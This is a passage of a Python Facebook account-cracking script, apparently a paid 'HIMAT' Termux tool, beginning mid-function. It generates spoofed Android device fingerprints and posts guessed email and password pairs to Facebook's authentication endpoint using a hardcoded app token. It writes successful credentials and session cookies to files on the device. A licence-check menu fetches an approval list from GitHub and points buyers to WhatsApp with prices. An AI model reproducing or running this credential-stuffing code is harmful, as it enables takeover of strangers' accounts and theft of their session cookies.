                        motorola= random.choice(['M Bot 54', 'M Bot 60', 'M1', 'M3', 'M3s', 'M5 Lite', 'M6 Note', 'Magic', 'Maimang 5', 'Mate 10 Lite Dual SIM', 'Mate 20 X (China)', 'Mate 8', 'MB526', 'Medias X', 'MI 2', 'MI 3W', 'Mi 4 LTE', 'MI 4i', 'MI 5', 'MI 5X', 'Mi A1', 'Mi Max', 'Mi Max 2', 'Mi Mix 2', 'Milestone', 'Miracle', 'Moment (Sprint)', 'Monza', 'Motion Plus', 'Moto C', 'Moto E2 (4G LTE)', 'Moto E3 Power', 'Moto E4', 'Moto E4 Plus', 'Moto E5', 'Moto E5 Plus', 'Moto G', 'Moto G 2nd Gen', 'Moto G Play', 'Moto G3', 'Moto G3 Turbo Edition', 'Moto G4', 'Moto G5 Plus', 'Moto G5s', 'Moto G5s Plus', 'Moto G6', 'Moto X', 'Moto X 2nd Gen (AT&T)', 'Moto Z', 'Multipad 2 Ultra Duo 8.0 3G', 'MultiPhone 3350 Duo', 'MultiPhone 4044 Duo', 'MultiPhone 5504 DUO', 'Multiphone 7600 Duo', 'MX2', 'MX380', 'MX5'])
                        mmp = random.choice(['13 Pro','Black Shark','Black Shark 2','Black Shark 3','Black Shark 3S','Black Shark 4','Black Shark 4 Pro','Black Shark 5','Black Shark 5 Pro','Black Shark Helo','Civi','Civi 2','Hongmi','Hongmi 1S','Hongmi 2','Hongmi 2 3G','Hongmi 2 4G','Hongmi 4G','Hongmi Note 1TD','Mi Box 4','Mi Cancro','Mi CC 9','Mi CC 9 Pro','Mi CC 9e','Mi CC9','Mi Laser Projector 150','Mi Max','Mi Max 2','Mi Max 3','Mi MAX2','Mi Max3','Mi Mix','Mi Mix 2','Mi Mix 2S','Mi Mix 3','Mi Mix 3 5G','Mi Mix 4','Mi Mix Fold','Mi Note 10','Mi Note 10 Lite','Mi Note 10 Pro','Mi Note 11','Mi Note 2','Mi Note 3','Mi Note 8','Mi Note LTE','Mi Note Pro','Mi Note10','Mi Note5','Mi One','Mi One C1','Mi One Plus','Mi Pad','Mi Pad 2','Mi Pad 3','Mi Pad 4','Mi Pad 4 Plus','Mi Pad 5','Mi Pad 5 Pro','Mi Pad 5 Pro 5G','Mi Pad4','Mi Pad5','Mi Play','Mi XL','Mi5','MiTV 4A','MiTV 4A Pro','MiTV 4C','MiTV 4I','MiTV 4S','MiTV 4X','MiTV P1','MiTV Q1','MiTV Stick','MiTV Stick 4K','Mix Fold 2','MT6765 G Series','Note 12 Pro','Pad 6 Pro','Pocophone F1','Qin 1s+','Qin 2','Qin 2 Pro','Redmi 11','Redmi 12','Redmi 2','Redmi 3','Redmi 4','Redmi 5','Redmi 6','Redmi 7','Redmi 8','Redmi 9','Redmi A1','Redmi A2','Redmi A3','Redmi K30','Redmi K40','Redmi K50','Redmi K60','Redmi note','Redmi Note 1','Redmi Note 10Redmi Note 11','Redmi Note 12','Redmi Note 12T','Redmi Note 13','Redmi Note 15 Pro','Redmi Note 2','Redmi Note 3','Redmi Note 4','Redmi Note 5','Redmi Note 5 Pro','Redmi Note 6','Redmi Note 7','Redmi Note 7 Pro','Redmi Note 8 Pro','Redmi Note 8T','Redmi Note 9','Redmi Note 9 5G','Redmi Note 9 Pro','Redmi Note 9 Pro 5G','Redmi Note 9 Pro Max','Redmi Note 9S','Redmi Note 9T','Redmi Note 9T 5G','Redmi Note Prime','Redmi Note10','Redmi Note10T','Redmi Note7','Redmi Note8','Redmi Note8T','Redmi Note9','Redmi Pad','Redmi Pro','Redmi S2','Redmi X','Redmi Y1','Redmi Y1 Lite','Redmi Y2','Redmi Y3','Redmi 2', 'Redmi 3', 'Redmi 3S', 'Redmi 4', 'Redmi 4A', 'Redmi 4X', 'Redmi 5', 'Redmi 5 Plus', 'Redmi 5A', 'Redmi 6', 'Redmi Note', 'Redmi Note 3', 'Redmi Note 4', 'Redmi Note 4X', 'Redmi Note 5', 'Redmi Note 5 Pro', 'Redmi Note 5A', 'Redmi Note 5A Prime', 'Redmi S2', 'Redmi Y1', 'Redmi Y1 Lite', 'Redmi Y2', 'Rex 60', 'Rex 80', 'Rhyme', 'RM-560', 'Ruby'])
                        mmm = random.choice(['Ruby', 'V10 (AT&T)', 'V10 (T-Mobile)', 'V10 (Verizon)', 'V1Max', 'V20', 'V20 (AT&T)', 'V20 (Sprint)', 'V20 (T-Mobile)', 'V20 (Verizon)', 'V3', 'V5', 'V5s', 'V7', 'V7 Plus', 'V808', 'V9', 'Valencia', 'Vdeo 2', 'Vega Iron 2 WiFi', 'Vibe K5', 'Vibe K5 Note', 'Vibe K5 Plus Dual SIM', 'Vibe X', 'Vibe Z', 'Vision', 'Vision 3 Dual SIM', 'Volt LS740', 'VR Bot 552', 'VX5500', 'Y21', 'Y21L', 'Y28', 'Y3 (2018)', 'Y336-U02', 'Y5 Dual SIM (2017)', 'Y5 II', 'Y5 Prime 2018 Dual SIM', 'Y51', 'Y51L', 'Y55L', 'Y6 (2018)', 'Y6 Dual SIM (2018)', 'Y6 Prime (2018)', 'Y65', 'Y66', 'Y69', 'Y71', 'Y81', 'Y83', 'Yota Phone 2', 'YP-GI1'])
                        bbbb = random.choice(['PQ3B.190801.002', 'PQ1A.181205.002.A1', 'G950FXXU4DSBA', 'G950FXXS5DSF1', 'G950FXXS8DTC6', 'G998USQU1ATCU', 'G985FXXU7DTJ2', 'N986BXXU1BTJ4', 'A525FXXU3AUG4', 'T970XXU3BUI7', 'F916BXXU1BTKF', 'N970FXXS8ETK4', 'G975USQU4ETG1', 'A715FXXU3ATI8', 'T500XXU3BUA8', 'OPM6.171019.030.K1', 'OPM2.171026.006.C1', 'TQ1A.230105.001.A3', 'SQ1A.211205.008', 'SD1A.210817.037.A1', 'RP1A.201005.004.A1', 'PQ1A.181205.006', 'N9F27L', 'PPR1.180610.011', 'PPR2.180905.006', 'QP1A.191105.003', 'RD1A.201105.003.C1', 'MMB29U', 'NDE63H', 'N4F26J', 'NMF27D', 'N4F26X', 'KOT49H', 'JWR66L', 'LMY48G', 'LMY48J', 'MDB08M', 'HLK75H', 'HLK75F', 'HRI83', 'HLK75C', 'EPE54B', 'G950FXXU3CRGH', 'G950FXXS6DTA1'])
                        mmmmm = random.choice(['Optimus Vu', 'OT-7025D', 'P10 Lite LTE', 'P2', 'P20 Lite', 'P30 Pro (Global)', 'P3400', 'P55 Max', 'P7 Max', 'P8 Lite', 'P9 Lite', 'Pacific 800i', 'Pearl 8100', 'Phoenix 2', 'Phone', 'Pixel', 'Pixel 3', 'Pixel XL', 'Pixi', 'Prada 3.0', 'Pre3', 'Primo GH7', 'Quad EVO Energy 5', 'Quantum 4', 'Radar 4G', 'Radar C110e', 'Realme 2', 'Red Rice', 'Redmi 2', 'Redmi 3', 'Redmi 4', 'Redmi 5', 'Redmi 5 Plus', 'Redmi 5A', 'Redmi 6', 'Redmi Note 3', 'Redmi Note 4', 'Redmi Note 5', 'Redmi S2', 'Redmi Y1', 'Redmi Y2', 'Rex 60', 'Rex 80', 'Rhyme', 'RM-560', 'Ruby', 'S4502M', 'S4505M', 'S4702M', 'S580', 'S616', 'S660', 'Sensation', 'SGH-E250', 'SGH-I547', 'SM-G485F', 'Spark', 'Star 3 Duos', 'Storm 9530', 'Stream', 'Stylo 2 Plus (T-Mobile)', 'Stylus 2', 'TM-4377', 'Torch 4G 9810'])
                        mmmm = random.choice(['Optimus Vu', 'OT-7025D', 'P10 Lite LTE', 'P2', 'P20 Lite', 'P30 Pro (Global)', 'P3400', 'P55 Max', 'P7 Max', 'P8 Lite', 'P9 Lite', 'Pacific 800i', 'Pearl 8100', 'Phoenix 2', 'Phone', 'Pixel', 'Pixel 3', 'Pixel XL', 'Pixi', 'Prada 3.0', 'Pre3', 'Primo GH7', 'Quad EVO Energy 5', 'Quantum 4', 'Radar 4G', 'Radar C110e', 'Realme 2', 'Red Rice', 'Redmi 2', 'Redmi 3', 'Redmi 4', 'Redmi 5', 'Redmi 5 Plus', 'Redmi 5A', 'Redmi 6', 'Redmi Note 3', 'Redmi Note 4', 'Redmi Note 5', 'Redmi S2', 'Redmi Y1', 'Redmi Y2', 'Rex 60', 'Rex 80', 'Rhyme', 'RM-560', 'Ruby', 'S4502M', 'S4505M', 'S4702M', 'S580', 'S616', 'S660', 'Sensation', 'SGH-E250', 'SGH-I547', 'SM-G485F', 'Spark', 'Star 3 Duos', 'Storm 9530', 'Stream', 'Stylo 2 Plus (T-Mobile)', 'Stylus 2', 'TM-4377', 'Torch 4G 9810'])
                        cph = random.choice(['CPH1979','CPH1983','CPH1987','CPH2005','CPH2009','CPH2015','CPH2059','CPH2061','CPH2065','CPH2069','CPH2071','CPH2073','CPH2077','CPH2091','CPH2095','CPH2099','CPH2137','CPH2139','CPH2145','CPH2161','CPH2185','CPH2201','CPH2209','CPH1801','CPH1803','CPH1805','CPH1809','CPH1827','CPH1837','CPH1851','CPH1853'])
                        network = random.choice(['Zong','null','Marshmallow','Telekom China','Awcc','Mtn','Salaam','Etisalat','Roshan'])
                        #ua = salar khanoo user agent update()
                        random_seed = random.Random()
                        adid = str(''.join(random_seed.choices(string.hexdigits, k=16)))
                        device_id = str(uuid.uuid4())
                        secure = str(uuid.uuid4())
                        family = str(uuid.uuid4())
                        accessToken = '350685531728|62f8ce9f74b12f84c123cc23437a4a32'
                        xd =str(''.join(random_seed.choices(string.digits, k=20)))
                        sm=['GT-', 'SM-']
                        sim_serials = f'["{xd}"]'
                        li = ['28','29','210']
                        li2 = random.choice(li)
                        j1 = ''.join(random.choice(digits) for _ in range(2))
                        jazoest = li2+j1
                        data = {'adid':str(uuid.uuid4()),'format':'json','device_id':str(uuid.uuid4()),'email':ids,'password':pas,'generate_analytics_claims':'1','community_id':'','cpl':'true','try_num':'1','family_device_id':str(uuid.uuid4()),'credentials_type':'password','source':'login','error_detail_type':'button_with_disabled','enroll_misauth':'false','generate_session_cookies':'1','generate_machine_id':'1','currently_logged_in_userid':'0','locale': 'en_GB','client_country_code': 'GB','fb_api_req_friendly_name':'authenticate','api_key':'62f8ce9f74b12f84c123cc23437a4a32','access_token':accees_token}
                        headers = {'User-Agent': generate_ua(), 'Accept-Encoding': 'gzip, deflate', 'Connection': 'Keep-Alive', 'Content-Type': 'application/x-www-form-urlencoded', 'Host': 'graph.facebook.com', 'X-FB-Net-HNI': str(random.randint(20000, 40000)), 'X-FB-SIM-HNI': str(random.randint(20000, 40000)), 'Authorization': 'OAuth 350685531728|62f8ce9f74b12f84c123cc23437a4a32', 'X-FB-Connection-Type': 'MOBILE.LTE', 'X-Tigon-Is-Retry': 'False', 'x-fb-session-id': 'nid=jiZ+yNNBgbwC;pid=Main;tid=132;nc=1;fc=0;bc=0;cid=62f8ce9f74b12f84c123cc23437a4a32', 'x-fb-device-group': '5120', 'X-FB-Friendly-Name': 'ViewerReactionsMutation', 'X-FB-Request-Analytics-Tags': 'graphservice', 'X-FB-HTTP-Engine': 'Liger', 'X-FB-Client-IP': 'True', 'X-FB-Server-Cluster': 'True', 'x-fb-connection-token': '62f8ce9f74b12f84c123cc23437a4a32'}
                        url = 'https://b-graph.facebook.com/auth/login'
                        twf = 'Login approval'+'s are on. '+'Expect an SMS'+' shortly with '+'a code to use'+' for log in'
                        po = requests.post(url,data=data,headers=headers).json()
                        if 'your account was locked' in po:
                                pass
                        elif 'session_key' in po:
                                try:
                                        uid = po['uid']
                                except:
                                        uid = ids
                                if str(uid) in oks:
                                        break
                                else:                                      
                                        print('\r\r\033[1;32m[HIMAT-OK] '+str(uid)+' | '+pas+'\033[1;97m')
                                        coki = ";".join(i["name"]+"="+i["value"] for i in po["session_cookies"])
                                        #print("\r\r\033[36;1m[ðŸª] Cookie : "+coki)
                                        open('/sdcard/HIMAT-rnd-COKIE.txt','a').write(str(uid)+'|'+pas+ ' | ' +coki+'\n')
                                        open('/sdcard/HIMAT-rnd-OK.txt','a').write(str(uid)+'|'+pas+'\n')
                                        oks.append(str(uid))
                                        break
                        elif 'www.facebook.com' in po['error']['message']:
                                try:
                                        uid = po['error']['error_data']['uid']
                                except:
                                        uid = ids
                                if uid in oks:pass
                                else:
                                        print('\r\r\x1b[1;31m[HIMAT-CP] '+str(uid)+' | '+pas+'\033[1;97m')
                                        open('/sdcard/HIMAT-rnd-CP.txt','a').write(str(uid)+'|'+pas+'\n')
                                        cps.append(str(ids))
                                        break
                        else:continue
                loop+=1
        except requests.exceptions.ConnectionError:
                time.sleep(20)        
        except Exception as e:
                pass
#----------[himat paid approval menu]----------#
def approval():
    os.system("clear")
    print(logo)
    uuid = str(os.geteuid())
    mrsalar=('Himat2x6b7b5c%s85b8n9nfdi%s'%(uuid,uuid))
    print(logo)
    os.system("clear");print(logo)
    print(f"\033[1;37m[•] 𝐘𝐎𝐔𝐑 𝐊𝐄𝐘 : \x1b[1;31m"+mrhimat)
    linex()
    try:
        system = requests.get("https://raw.githubusercontent.com/SaLarKhAnOo2004/SALAR/refs/heads/main/approval.txt").text 
        if mrsalar in system:
            print()
            msg = str(os.geteuid()) 
            time.sleep(1) 
            menu()
            pass 
        else: 
            print('\033[1;37m[•] 𝐍??𝐖 𝐈𝐓 𝐖𝐈𝐋𝐋 𝐖𝐎𝐑𝐊 𝐖𝐄𝐋𝐋 𝐈𝐍 𝐀𝐋𝐋 𝐂𝐎𝐔𝐍𝐓𝐑𝐈𝐄𝐒')
            linex()
            print('\033[1;37m[•] 𝐍𝐎𝐓𝐄𝐒 : 𝐇𝐈𝐌𝐀𝐓 𝐓𝐎𝐎𝐋𝐒 𝐂𝐀𝐍 𝐁𝐔𝐘 𝐈𝐍 𝐀𝐋𝐋 𝐂𝐎𝐔𝐍𝐓𝐑𝐈𝐄𝐒')
            linex()
            print('\033[1;37m[•] 𝐏𝐀𝐈𝐃 𝐀𝐅𝐆 <> 𝐏𝐀𝐊')
            linex()
            print('\033[1;37m[•] 𝐅𝐎𝐑 10 𝐃𝐀𝐘𝐒 100 𝐀𝐅𝐆 || 𝐅𝐎𝐑 10 𝐃𝐀𝐘𝐒 300 𝐏𝐊𝐑')
            print('\033[1;37m[•] 𝐅𝐎𝐑 15 𝐃𝐀𝐘𝐒 150 𝐀𝐅𝐆 || 𝐅𝐎𝐑 15 𝐃𝐀𝐘𝐒 350 𝐏𝐊𝐑')
            print('\033[1;37m[•] 𝐅𝐎𝐑 30 𝐃𝐀𝐘𝐒 300 𝐀𝐅𝐆 || 𝐅𝐎𝐑 30 𝐃𝐀𝐘𝐒 400 𝐏𝐊𝐑')
            linex()
            print('\033[1;37m[1] 𝐀𝐏𝐏𝐑𝐎𝐕𝐀𝐋 𝐅𝐎𝐑 10 𝐃𝐀𝐘𝐒')
            print('\033[1;37m[2] 𝐀𝐏𝐏𝐑𝐎𝐕𝐀𝐋 𝐅𝐎𝐑 15 𝐃𝐀𝐘𝐒')
            print('\033[1;37m[3] 𝐀𝐏𝐏𝐑𝐎𝐕𝐀𝐋 𝐅𝐎𝐑 30 𝐃𝐀𝐘𝐒')
            linex()
            Picchi = input('Select Buy Option : ')
            os.system("clear")
            print(logo)
            print(f"\033[1;37m[•] 𝐘𝐎𝐔𝐑 𝐊𝐄𝐘 :\033[31;1m{mrsalar}")
            linex()
            print("\033[1;37m[•] 𝐓𝐎𝐎𝐋𝐒    : 𝐅𝐁 𝐂𝐋𝐎𝐍𝐈𝐍𝐆");
            linex()
            print("\033[1;37m[•] 𝐍𝐎𝐓𝐄 : 𝐋𝐅 𝐘𝐎𝐔 𝐀𝐑𝐄 𝐅𝐑𝐄𝐄 𝐔𝐒𝐄𝐑 𝐃𝐎𝐍𝐓 𝐂𝐎𝐌𝐄 𝐈𝐁")
            linex()
            print('\033[1;37m[•] 𝐅𝐈𝐋𝐄 𝐂𝐑𝐀𝐂𝐊 \n[•] 𝐑𝐀𝐍𝐃𝐎𝐌 𝐂𝐑𝐀𝐂𝐊 \n[•] 𝐆𝐌𝐀𝐈𝐋 𝐂𝐑𝐀𝐂𝐊 \n[•] 𝐎𝐋𝐃 𝐂𝐑𝐀𝐂𝐊 \n[•] 𝐄𝐗𝐈𝐓 𝐏𝐑𝐎𝐆𝐑𝐀𝐌')
            linex()
            url_wa = "https://api.whatsapp.com/send?phone=+93707266012&text="
            choice = input("Enter your choice  : ")
            tks = ("Hello DrHimat Sir, I Need To Buy Your DrHimat Tools Please Accept My Key To Premium\n\n Name : "+choice+"\n Key : "+mrhimat+"\n Buy Select : "+Picchi)
            subprocess.check_output(["am", "start", url_wa+(tks)]);time.sleep(2)
            print('\033[1;37m=\033[1;91m=\033[1;37m=\033[1;91m=\033[1;37m=\033[1;91m=\033[1;37m=\033[1;91m=\033[1;37m=\033[1;91m=\033[1;37m=\033[1;91m=\033[1;37m=\033[1;91m=\033[1;37m=\033[1;91m=\033[1;37m=\033[1;91m=\033[1;37m=\033[1;91m=\033[1;37m=\033[1;91m=\033[1;37m=\033[1;91m=\033[1;37m=\033[1;91m=\033[1;37m=\033[1;91m=\033[1;37m=\033[1;91m=\033[1;37m=\033[1;91m=\033[1;37m=\033[1;91m=\033[1;37m=\033[1;91m=\033[1;37m=\033[1;91m=\033[1;37m=\033[1;91m=\033[1;37m=\033[1;91m=\033[1;37m=\033[1;91m=\033[1;37m=\033[1;91m=\033[1;37m=\033[1;91m=\033[1;37m=\033[1;91m=\033[1;37m=\033[1;91m=\033[1;37m=\033[1;91m=\033[1;37m\n Run again with permission from admin')
            approval()
    except: 
        sys.exit()
try:
    menu()
    #approval()
except requests.exceptions.ConnectionError:
    print('\n No internet connection ...')
    exit()
except:exit()
